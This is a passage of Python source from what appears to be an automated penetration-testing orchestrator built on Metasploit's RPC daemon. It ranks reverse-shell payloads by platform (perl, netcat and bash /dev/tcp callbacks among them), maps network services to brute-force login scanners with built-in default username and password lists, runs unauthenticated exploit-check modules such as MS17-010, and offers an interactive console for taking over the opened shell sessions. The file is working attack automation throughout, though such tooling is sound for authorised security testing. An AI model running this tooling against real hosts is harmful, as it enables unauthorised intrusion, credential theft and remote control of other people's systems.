    text = f"{getattr(host, 'os_match', '')}".lower()
    return "x64" in text or "64-bit" in text or "x86_64" in text


def _payload_prefs(platform, x64):
    """Preferred reverse payloads for a platform, shell payloads first. The goal is
    to prove code execution (a shell calling back is proof the host is compromised),
    not to maintain rich post-exploitation access, so command and native shell
    payloads are preferred. They also avoid a meterpreter option-serialization issue
    that some msfrpcd builds reject (AutoLoadExtensions must be a scalar), which
    blocks meterpreter payloads outright. Meterpreter stays as a last-resort fallback
    for modules that only offer it."""
    prefs = []
    if platform == "windows":
        if x64:
            prefs += [
                "windows/x64/shell/reverse_tcp",
                "windows/x64/shell_reverse_tcp",
            ]
        prefs += [
            "windows/shell/reverse_tcp",
            "windows/shell_reverse_tcp",
        ]
    elif platform == "linux":
        if x64:
            prefs += [
                "linux/x64/shell/reverse_tcp",
                "linux/x64/shell_reverse_tcp",
            ]
        prefs += [
            "linux/x86/shell/reverse_tcp",
            "linux/x86/shell_reverse_tcp",
        ]
    elif platform == "osx":
        prefs += [
            "osx/x64/shell_reverse_tcp",
        ]
    elif platform == "unix":
        # Order by reliability on old and hardened targets. Interpreter payloads
        # (perl, python) are almost always present and need no shell networking
        # features. netcat and telnet (cmd/unix/reverse) follow. reverse_bash is
        # LAST: it depends on bash /dev/tcp, which many targets (older
        # Metasploitable-era bash, dash, bash built without net redirections)
        # do not provide, so it fires but the callback never opens.
        prefs += [
            "cmd/unix/reverse_perl",
            "cmd/unix/reverse_python",
            "cmd/unix/reverse_netcat",
            "cmd/unix/reverse_openssl",
            "cmd/unix/reverse",
            "cmd/unix/reverse_bash",
        ]
    elif platform == "java":
        # java targets deliver a JVM payload, so the generic and native
        # command shells below never produce a session here; the working java
        # payloads must rank ahead of them. Command shell first per the
        # shell-over-meterpreter preference, with java meterpreter (what msf
        # itself defaults to for these modules) as the java fallback.
        prefs += ["java/shell/reverse_tcp", "java/shell_reverse_tcp",
                  "java/jsp_shell_reverse_tcp",
                  "java/meterpreter/reverse_tcp"]
    elif platform == "php":
        prefs += ["php/reverse_php"]
    elif platform == "python":
        prefs += ["python/shell_reverse_tcp"]
    # generic shell fallbacks come before any platform meterpreter below, so a
    # module offering only meterpreter plus a generic shell still proves execution
    # with the shell. Meterpreter platform payloads are appended last as the true
    # last resort for modules that offer nothing else.
    prefs += ["generic/shell_reverse_tcp", "cmd/unix/reverse_perl",
              "cmd/unix/reverse_python", "cmd/unix/reverse_netcat",
              "cmd/unix/reverse", "cmd/unix/reverse_bash"]
    if platform == "windows":
        if x64:
            prefs += ["windows/x64/meterpreter/reverse_tcp",
                      "windows/x64/meterpreter_reverse_tcp"]
        prefs += ["windows/meterpreter/reverse_tcp",
                  "windows/meterpreter_reverse_tcp"]
    elif platform == "linux":
        if x64:
            prefs += ["linux/x64/meterpreter/reverse_tcp",
                      "linux/x64/meterpreter_reverse_tcp"]
        prefs += ["linux/x86/meterpreter/reverse_tcp",
                  "linux/x86/meterpreter_reverse_tcp"]
    elif platform in ("java", "php", "python", "osx"):
        prefs += [f"{platform}/meterpreter/reverse_tcp"]
    return prefs


def _select_payloads(exploit, full_module, host, platform=None):
    """Return compatible reverse payloads for this module in reliability order,
    best first. This is the ordered form of _select_payload used by the fire
    fallback: if the first payload fires but never calls back, the next is tried.
    Preference order comes first (platform command shells, then generic, then
    meterpreter), followed by any remaining reverse payloads, with bind payloads
    last. Returns [] when the module exposes no payloads."""
    try:
        compat = set(exploit.payloads or [])
    except Exception as e:
        logger.warning("could not list payloads for %s: %s", full_module, e)
        return []
    if not compat:
        return []
    if platform is None:
        platform = _platform_from_module(full_module) or _platform_from_host(host)
    x64 = _is_x64(host)
    ordered = []
    seen = set()
    for p in _payload_prefs(platform, x64):
        if p in compat and p not in seen:
            ordered.append(p)
            seen.add(p)
    # remaining reverse (non-bind) payloads the prefs did not name, shells first
    rest_shell = sorted(p for p in compat if p not in seen
                        and "reverse" in p and "bind" not in p
                        and "meterpreter" not in p)
    rest_rev = sorted(p for p in compat if p not in seen
                      and "reverse" in p and "bind" not in p)
    for p in rest_shell + rest_rev:
        if p not in seen:
            ordered.append(p)
            seen.add(p)
    # bind and anything else last, so a callback-based payload is always tried first
    if not ordered:
        tail = sorted(compat)
        if tail:
            logger.warning("no reverse payload for %s; falling back to %s",
                           full_module, tail[0])
            return tail[:1]
    return ordered


def _select_payload(exploit, full_module, host, platform=None):
    """Pick the single best reverse payload (first of _select_payloads). Kept for
    callers that want one payload without the fallback loop."""
    ordered = _select_payloads(exploit, full_module, host, platform=platform)
    return ordered[0] if ordered else None


def _is_user_opt(name):
    """Option name that takes a username (USERNAME, SMBUser, HttpUsername, ...)."""
    n = name.lower()
    return n in ("user", "login") or n.endswith("user") or n.endswith("username")


def _is_pass_opt(name):
    """Option name that takes a password (PASSWORD, SMBPass, HttpPassword, ...)."""
    n = name.lower()
    return n == "pass" or n.endswith("pass") or n.endswith("password")


def _apply_options(mod, pairs):
    """Set each (key, value) the module actually declares as an option. Returns a
    list of (key, value, reason) for any set the module rejected (bad type, value
    not in enums, and so on). A rejected set is recorded and surfaced, never
    swallowed, so a flaw is never hidden behind an option that silently did not
    take. Keys the module does not declare are skipped without comment."""
    failures = []
    declared = set(mod.options)
    for key, val in pairs:
        if key not in declared:
            continue
        try:
            mod[key] = val
        except Exception as e:
            failures.append((key, val, str(e)))
    return failures


def _session_targets_host(sdict, rhost):
    """True if a session's recorded peer/target matches rhost. MSF exposes the
    target variously as session_host, target_host, or the ip half of tunnel_peer
    (ip:port), so all are checked."""
    if not rhost:
        return False
    for key in ("session_host", "target_host"):
        if str(sdict.get(key) or "") == rhost:
            return True
    peer = str(sdict.get("tunnel_peer") or "")
    if peer:
        # tunnel_peer is the TARGET side for a reverse session (ip:port)
        return peer.rsplit(":", 1)[0] == rhost
    return False


def _session_lport(sdict):
    """The handler LPORT a session came back on, from tunnel_local (ip:port) if
    present, as a string. Empty when unavailable."""
    local = str(sdict.get("tunnel_local") or "")
    if ":" in local:
        return local.rsplit(":", 1)[-1]
    return ""


def _lhost_for(target):
    """Source IP the kernel would use to reach target. UDP connect consults the
    routing table without sending packets, so this works offline."""
    fam = socket.AF_INET6 if ":" in target else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_DGRAM)
    try:
        s.connect((target, 9))
        return s.getsockname()[0]
    except Exception:
        return None
    finally:
        s.close()


__all__ = ["MsfConfig", "MsfClient", "MsfUnavailable", "RANK_VALUES"]


# --- credential brute forcing ----------------------------------------------
# Seclists base lists the locate() resolver searches for. The orchestrator stores
# the resolved absolute paths in .orchestration_config and reuses them; if locate
# returns nothing it falls back to the small built-in lists below.
BRUTE_USER_SEED = "top-usernames-shortlist.txt"
BRUTE_PASS_SEED = "10k-most-common.txt"

_BUILTIN_USERS = [
    "root", "admin", "administrator", "user", "guest", "msfadmin",
    "postgres", "mysql", "sa", "tomcat", "ubuntu", "oracle", "test",
    "service", "operator",
]
_BUILTIN_PASSWORDS = [
    "", "password", "123456", "admin", "root", "toor", "msfadmin",
    "postgres", "mysql", "sa", "tomcat", "changeme", "letmein", "12345678",
    "password123", "welcome", "test", "guest", "qwerty", "abc123",
]

# nmap service name (lowercased) -> MSF login scanner. RDP is intentionally
# absent: stock MSF has no working rdp_login, so RDP services are skipped.
_LOGIN_MODULES = {
    "ssh": "auxiliary/scanner/ssh/ssh_login",
    "ftp": "auxiliary/scanner/ftp/ftp_login",
    "telnet": "auxiliary/scanner/telnet/telnet_login",
    "mysql": "auxiliary/scanner/mysql/mysql_login",
    "postgresql": "auxiliary/scanner/postgres/postgres_login",
    "postgres": "auxiliary/scanner/postgres/postgres_login",
    "ms-sql-s": "auxiliary/scanner/mssql/mssql_login",
    "mssql": "auxiliary/scanner/mssql/mssql_login",
    "microsoft-ds": "auxiliary/scanner/smb/smb_login",
    "netbios-ssn": "auxiliary/scanner/smb/smb_login",
    "smb": "auxiliary/scanner/smb/smb_login",
    "vnc": "auxiliary/scanner/vnc/vnc_login",
    "redis": "auxiliary/scanner/redis/redis_login",
    "exec": "auxiliary/scanner/rservices/rexec_login",
    "login": "auxiliary/scanner/rservices/rlogin_login",
    "shell": "auxiliary/scanner/rservices/rsh_login",
}
# Port fallback when the nmap service name is unrecognized.
_LOGIN_PORTS = {
    22: "auxiliary/scanner/ssh/ssh_login",
    21: "auxiliary/scanner/ftp/ftp_login",
    23: "auxiliary/scanner/telnet/telnet_login",
    3306: "auxiliary/scanner/mysql/mysql_login",
    5432: "auxiliary/scanner/postgres/postgres_login",
    1433: "auxiliary/scanner/mssql/mssql_login",
    445: "auxiliary/scanner/smb/smb_login",
    139: "auxiliary/scanner/smb/smb_login",
    5900: "auxiliary/scanner/vnc/vnc_login",
    6379: "auxiliary/scanner/redis/redis_login",
    512: "auxiliary/scanner/rservices/rexec_login",
    513: "auxiliary/scanner/rservices/rlogin_login",
    514: "auxiliary/scanner/rservices/rsh_login",
}

_BRUTE_SUCCESS_RE = re.compile(r"Success:\s*'([^']*)'")
_BRUTE_SUCCESS_ALT_RE = re.compile(r"Login Successful:\s*([^\s,()]+)",
                                   re.IGNORECASE)


def login_module_for(service_name, port):
    """The MSF login scanner for a service, by nmap name then port, or "" if the
    service has no login scanner we run (e.g. http, rdp)."""
    if service_name:
        mod = _LOGIN_MODULES.get(service_name.strip().lower())
        if mod:
            return mod
    return _LOGIN_PORTS.get(int(port) if port else 0, "")


# Login scanners that open a real interactive session on success. These are the
# only ones the engine runs as a seeded opener (one verified credential into a
# session); every other login scanner opens a protocol-client session that is a
# credential result, not a compromise, so there is nothing for an opener to land.
_SESSION_CAPABLE_LOGINS = frozenset({
    "auxiliary/scanner/ssh/ssh_login",
    "auxiliary/scanner/ftp/ftp_login",
    "auxiliary/scanner/telnet/telnet_login",
    "auxiliary/scanner/rservices/rexec_login",
    "auxiliary/scanner/rservices/rlogin_login",
    "auxiliary/scanner/rservices/rsh_login",
})


def is_session_capable_login(login_module):
    """True when this login scanner opens an interactive session on success, so a
    seeded opener is worth firing against it."""
    return login_module in _SESSION_CAPABLE_LOGINS


MYSQL_LOGIN_MODULE = "auxiliary/scanner/mysql/mysql_login"
_VERSION_RE = re.compile(r"(\d+)\.(\d+)")


def mysql_handshake_safe(version):
    """True only when a MySQL version banner is 5.5 or newer. Metasploit 6.3+
    replaced the mysql gem with Rex::Proto::MySQL, which mishandles the pre-4.1
    handshake and aborts with scramble_length(0) != length of scramble(21) before
    testing any credential, so mysql_login recovers nothing against a pre-5.5
    server. An absent or unparseable banner is treated as unsafe, so NSE owns the
    recovery rather than the engine firing a module that cannot authenticate."""
    m = _VERSION_RE.search(version or "")
    if not m:
        return False
    return (int(m.group(1)), int(m.group(2))) >= (5, 5)


# Search-matched modules that are never run: soap_xml guesses SOAP action names
# one request at a time and reports every answered request, even HTTP 500, as a
# hit; it proves nothing and floods the device it is pointed at.
_NEVER_RUN = frozenset({"auxiliary/scanner/http/soap_xml"})
# [+] lines kept as the proof of one auxiliary module run.
_AUX_PROOF_LINES = 10

# nmap service name (lowercased) -> unauthenticated/misconfiguration auxiliary
# modules that prove access with no credentials. They run and report; MSF's [+]
# lines are the proof. Curated to well-known stock modules; extend per site.
# smb_enumshares is deliberately absent: it prints share names with no tested
# permission, and a list of names is not access.
_UNAUTH_MODULES = {
    "ftp": ["auxiliary/scanner/ftp/anonymous"],
    "microsoft-ds": ["auxiliary/scanner/smb/smb_ms17_010",
                     "auxiliary/scanner/smb/smb_enumusers"],
    "netbios-ssn": ["auxiliary/scanner/smb/smb_ms17_010"],
    "smb": ["auxiliary/scanner/smb/smb_ms17_010"],
    "redis": ["auxiliary/scanner/redis/redis_server"],
    "mongodb": ["auxiliary/scanner/mongodb/mongodb_login"],
    "elasticsearch": ["auxiliary/scanner/elasticsearch/indices_enum"],
    "couchdb": ["auxiliary/scanner/couchdb/couchdb_enum"],
    "rsync": ["auxiliary/scanner/rsync/modules_list"],
    "nfs": ["auxiliary/scanner/nfs/nfsmount"],
    "vnc": ["auxiliary/scanner/vnc/vnc_none_auth"],
    "memcached": ["auxiliary/gather/memcached_extractor"],
    "java-rmi": ["auxiliary/scanner/misc/java_rmi_server"],
}
# Port fallback when the nmap service name is unrecognized.
_UNAUTH_PORTS = {
    21: ["auxiliary/scanner/ftp/anonymous"],
    445: ["auxiliary/scanner/smb/smb_ms17_010"],
    139: ["auxiliary/scanner/smb/smb_ms17_010"],
    6379: ["auxiliary/scanner/redis/redis_server"],
    27017: ["auxiliary/scanner/mongodb/mongodb_login"],
    9200: ["auxiliary/scanner/elasticsearch/indices_enum"],
    5984: ["auxiliary/scanner/couchdb/couchdb_enum"],
    873: ["auxiliary/scanner/rsync/modules_list"],
    2049: ["auxiliary/scanner/nfs/nfsmount"],
    5900: ["auxiliary/scanner/vnc/vnc_none_auth"],
    11211: ["auxiliary/gather/memcached_extractor"],
    1099: ["auxiliary/scanner/misc/java_rmi_server"],
}


def unauth_modules_for(service_name, port):
    """Unauth/misconfig auxiliary modules for a detected service, by nmap service
    name first, then port. Returns a list, possibly empty."""
    mods = []
    if service_name:
        mods = _UNAUTH_MODULES.get(service_name.strip().lower(), [])
    if not mods and port:
        mods = _UNAUTH_PORTS.get(int(port), [])
    return list(mods)


def locate_wordlist(filename):
    """`locate <filename>`, returning the best existing absolute path or "".
    Prefers a hit under a seclists directory, else the first existing hit."""
    try:
        proc = subprocess.run(
            ["locate", filename], stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
            timeout=20, text=True)
    except (OSError, subprocess.SubprocessError):
        return ""
    hits = [ln.strip() for ln in proc.stdout.splitlines()
            if ln.strip() and os.path.isfile(ln.strip())]
    if not hits:
        return ""
    seclists = [h for h in hits if "seclists" in h.lower()]
    return (seclists or hits)[0]


def write_builtin_wordlists():
    """Write the small built-in user/password lists to temp files and return
    (user_path, pass_path). The caller removes them when the brute phase ends."""
    import tempfile

    def _write(lines):
        fd, path = tempfile.mkstemp(prefix=".brute_", suffix=".lst")
        with os.fdopen(fd, "w") as f:
            f.write("\n".join(lines) + "\n")
        return path

    return _write(_BUILTIN_USERS), _write(_BUILTIN_PASSWORDS)


def _login_proof(data):
    """The module's own success line from a seeded login's output, as one-line
    proof of verified access when no session was opened (ftp). Returns the first
    line carrying a Success or Login Successful marker, trimmed of the MSF prefix,
    or "" when the login did not report success."""
    for line in data.splitlines():
        if _BRUTE_SUCCESS_RE.search(line) or _BRUTE_SUCCESS_ALT_RE.search(line):
            text = line.strip()
            if "] " in text:
                text = text.split("] ", 1)[1].strip()
            return text
    return ""


def _parse_brute_creds(data, service, port, module):
    """Credentials from a login scanner's console output. MSF prints
    `[+] host:port - Success: 'user:pass' (...)`. STOP_ON_SUCCESS yields one
    success per service, but several are tolerated and de-duplicated. Session
    attribution is NOT done here: MSF broadcasts the 'session N opened' event to
    every console reading concurrently, so scraping it double-counts other modules'
    sessions. Sessions are read from the session list instead (see
    MsfClient._brute_sessions_for)."""
    raw = []
    for line in data.splitlines():
        m = _BRUTE_SUCCESS_RE.search(line) or _BRUTE_SUCCESS_ALT_RE.search(line)
        if m and m.group(1) not in raw:
            raw.append(m.group(1))
    creds = []
    for item in raw:
        user, sep, pw = item.partition(":")
        creds.append(Credential(service=service or "", port=int(port or 0),
                                username=user, password=pw if sep else "",
                                module=module))
    return creds


# --- session console: python msf.py [-i ID | -k ID... | -K] ----------------
# Sessions opened during a run live inside msfrpcd, not in this process, so they
# are reachable from any RPC client while the daemon runs. This entry point lists
# them, attaches an interactive prompt to one, or closes one, several, or all,
# reusing the run's stored password.

_SESSION_CONFIG_FILE = ".orchestration_config"


def _load_rpc_password(explicit):
    if explicit:
        return explicit
    env = os.environ.get("MSF_RPC_PASS")
    if env:
        return env
    try:
        import json
        with open(_SESSION_CONFIG_FILE) as f:
            pw = json.load(f).get("msf_rpc_password", "")
        if isinstance(pw, str) and pw:
            return pw
    except (OSError, ValueError):
        pass
    return ""


def _print_sessions(sessions):
    from rich import box
    from rich.console import Console
    from rich.table import Table
    console = Console()
    if not sessions:
        console.print("no open sessions (the daemon may have been restarted, or a "
                      "run with no open sessions stopped it on exit)")
        return
    t = Table(box=box.SIMPLE_HEAD)
    t.add_column("ip", no_wrap=True)
    t.add_column("host", overflow="ellipsis")
    t.add_column("module", overflow="ellipsis")
    t.add_column("session")
    t.add_column("payload", overflow="ellipsis")
    for sid, meta in sessions.items():
        ip = (meta.get("session_host") or meta.get("target_host")
              or _peer_host(meta.get("tunnel_peer", "")))
        module = meta.get("via_exploit") or "-"
        payload = (meta.get("via_payload") or "").removeprefix("payload/") or "-"
        t.add_row(str(ip or "-"), "-", module, str(sid), payload)
    console.print(t)


def _sessions_json(sessions):
    """Emit the live session list as JSON on stdout, for programmatic callers such
    as the console. Same fields the table shows, machine-readable."""
    import json as _json
    out = []
    for sid, meta in (sessions or {}).items():
        ip = (meta.get("session_host") or meta.get("target_host")
              or _peer_host(meta.get("tunnel_peer", "")))
        out.append({
            "session_id": str(sid),
            "ip": str(ip or ""),
            "module": meta.get("via_exploit") or "",
            "payload": (meta.get("via_payload") or "").removeprefix("payload/"),
            "type": str(meta.get("type", "")),
            "info": str(meta.get("info", "")),
        })
    print(_json.dumps({"sessions": out}))


def _peer_host(peer):
    """IP from a 'host:port' tunnel peer, tolerating IPv6 in brackets."""
    peer = (peer or "").strip()
    if peer.startswith("[") and "]" in peer:
        return peer[1:peer.index("]")]
    return peer.rsplit(":", 1)[0] if ":" in peer else peer


def _kill_sessions(client, ids):
    """Stop each session id in turn, printing one result line per id. Returns the
    number actually closed."""
    closed = 0
    for sid in ids:
        try:
            ok = client.session_stop(sid)
        except Exception as e:
            print(f"session {sid}: error closing: {e}")
            continue
        if ok:
            print(f"session {sid}: closed")
            closed += 1
        else:
            print(f"session {sid}: not found")
    return closed


def _shell_read(handle):
    """Read shell output without choking when the RPC response has no 'data' key.
    pymetasploit3's ShellSession.read() indexes response['data'] directly, so an
    empty or error response raises KeyError('data') and hides the real reason. This
    reads the same RPC and returns the data if present, an empty string when there
    is simply nothing to read, or a surfaced error message so it is visible instead
    of masked."""
    try:
        resp = handle.rpc.call("session.shell_read", [handle.sid])
    except Exception:
        try:
            return handle.read()
        except Exception as e:
            return f"[read error: {e}]\n"
    if isinstance(resp, dict):
        if resp.get("data") is not None:
            return resp["data"]
        if resp.get("error"):
            return "[msf] " + str(resp.get("error_message") or resp) + "\n"
        return ""
    return str(resp)


def _session_console(client, sid):
    handle, stype = client.session_handle(sid)
    if handle is None:
        if stype:
            print(f"session {sid} is type '{stype}', which is not an interactive "
                  f"shell or meterpreter console and cannot be attached here.")
            print("use the Metasploit console directly for this session type.")
        else:
            print(f"session {sid} not found. open sessions:")
            _print_sessions(client.session_list())
        return
    print(f"attached to session {sid} ({stype}); 'exit' or Ctrl-D detaches "
          "(the session stays open)\n")
    try:
        if stype != "meterpreter":
            _shell_read(handle)            # drain any pending banner
        else:
            handle.read()
    except Exception:
        pass
    while True:
        try:
            cmd = input("session> ")
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if cmd.strip() in ("exit", "quit"):
            break
        if not cmd.strip():
            continue
        try:
            if stype == "meterpreter":
                sys.stdout.write(handle.run_with_output(cmd + "\n", ["\n"]))
            else:
                handle.write(cmd + "\n")
                time.sleep(0.4)
                sys.stdout.write(_shell_read(handle))
            sys.stdout.flush()
        except Exception as e:
            print(f"error: {e}")
    print("detached; session left open in msfrpcd")


def _main(argv=None):
    import argparse
    p = argparse.ArgumentParser(
        prog="msf.py",
        description="list, attach to, or close sessions in the orchestrator's "
                    "msfrpcd")
    action = p.add_mutually_exclusive_group()
    action.add_argument("-i", "--interact", metavar="ID",
                        help="attach an interactive prompt to a session id")
    action.add_argument("-k", "--kill", nargs="+", metavar="ID",
                        help="close the given session id(s)")
    action.add_argument("-K", "--kill-all", action="store_true",
                        help="close all open sessions")
    p.add_argument("-y", "--yes", action="store_true",
                   help="skip the confirmation prompt for --kill-all")
    p.add_argument("--json", action="store_true",
                   help="print the session list as JSON (for the console)")
    p.add_argument("--host", default=None)
    p.add_argument("--port", type=int, default=None)
    p.add_argument("--user", default=None)
    p.add_argument("--password", default=None,
                   help=f"else MSF_RPC_PASS env, else {_SESSION_CONFIG_FILE}")
    ssl = p.add_mutually_exclusive_group()
    ssl.add_argument("--ssl", dest="ssl", action="store_true", default=None)
    ssl.add_argument("--no-ssl", dest="ssl", action="store_false")
    args = p.parse_args(argv)
    cfg = MsfConfig.from_env(
        host=args.host, port=args.port, username=args.user, ssl=args.ssl,
        password=_load_rpc_password(args.password))
    if not cfg.password:
        sys.exit("no msfrpcd password: pass --password, set MSF_RPC_PASS, or run "
                 f"from the directory holding {_SESSION_CONFIG_FILE}")
    try:
        client = MsfClient(cfg).connect()
    except MsfUnavailable as e:
        sys.exit(f"{e}\nis msfrpcd still running? check: pgrep -af msfrpcd")
    try:
        if args.kill_all:
            sessions = client.session_list()
            if not sessions:
                print("no open sessions to close")
                return
            ids = list(sessions.keys())
            if not args.yes:
                if not sys.stdin.isatty():
                    sys.exit("refusing to close all sessions non-interactively; "
                             "pass --yes")
                _print_sessions(sessions)
                resp = input(f"\nClose all {len(ids)} session(s)? [y/N] "
                             ).strip().lower()
                if resp not in ("y", "yes"):
                    sys.exit("aborted")
            n = _kill_sessions(client, ids)
            print(f"closed {n} of {len(ids)} session(s)")
        elif args.kill:
            n = _kill_sessions(client, args.kill)
            print(f"closed {n} of {len(args.kill)} session(s)")
        elif args.interact:
            _session_console(client, args.interact)
        elif args.json:
            _sessions_json(client.session_list())
        else:
            _print_sessions(client.session_list())
    finally:
        client.close()


def _reexec_into_venv():
    """Standalone use of the session tools needs pymetasploit3, which lives in the
    engine's root-owned venv, not system Python. If this interpreter cannot import
    it but the venv exists, re-exec there so `python msf.py` works the way the
    orchestrator does. The venv is built by the orchestrator (root); if it is not
    present this returns and the normal import error explains what to do."""
    venv_dir = os.environ.get("VAPT_VENV_DIR", "/opt/va-pt-venv")
    venv_python = os.path.join(venv_dir, "bin", "python")
    if os.environ.get("VAPT_MSF_REEXEC"):
        return
    if os.path.realpath(sys.prefix) == os.path.realpath(venv_dir):
        return
    if not os.access(venv_python, os.X_OK):
        return
    try:
        import pymetasploit3  # noqa: F401
        return
    except ImportError:
        pass
    os.environ["VAPT_MSF_REEXEC"] = "1"
    try:
        os.execv(venv_python,
                 [venv_python, os.path.abspath(__file__)] + sys.argv[1:])
    except OSError:
        return


if __name__ == "__main__":
    _reexec_into_venv()
    _main()
